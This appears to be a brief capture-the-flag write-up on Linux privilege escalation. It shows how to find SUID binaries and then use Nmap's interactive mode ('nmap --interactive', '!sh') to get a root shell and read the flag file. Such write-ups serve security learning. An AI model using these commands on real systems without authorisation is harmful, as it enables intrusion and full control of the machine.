---
icon: id-card
---

# SUID (Nmap) - Linux Privilege Escalation

#### SUID File Discovery

We look for files with the SUID bit enabled using the following command:

```bash
find / -perm -4000 2>/dev/null
```

<figure><img src="../../.gitbook/assets/image (886).png" alt=""><figcaption></figcaption></figure>

#### Identification de Nmap

Among the files listed we find **Nmap**.

#### Exploitation

Nmap can be used in interactive mode to execute commands as root. Here are the steps:

Launch Nmap in interactive mode :

```bash
nmap --interactive
```

Run commands like root, for example:

```bash
!whoami
```

It shows "root".

<figure><img src="../../.gitbook/assets/image (887).png" alt="" width="563"><figcaption></figcaption></figure>

Get a root shell :

```bash
!sh
```

Once in the root shell, access the **root file. txt** to recover the flag.

<figure><img src="../../.gitbook/assets/image (888).png" alt="" width="563"><figcaption></figcaption></figure>
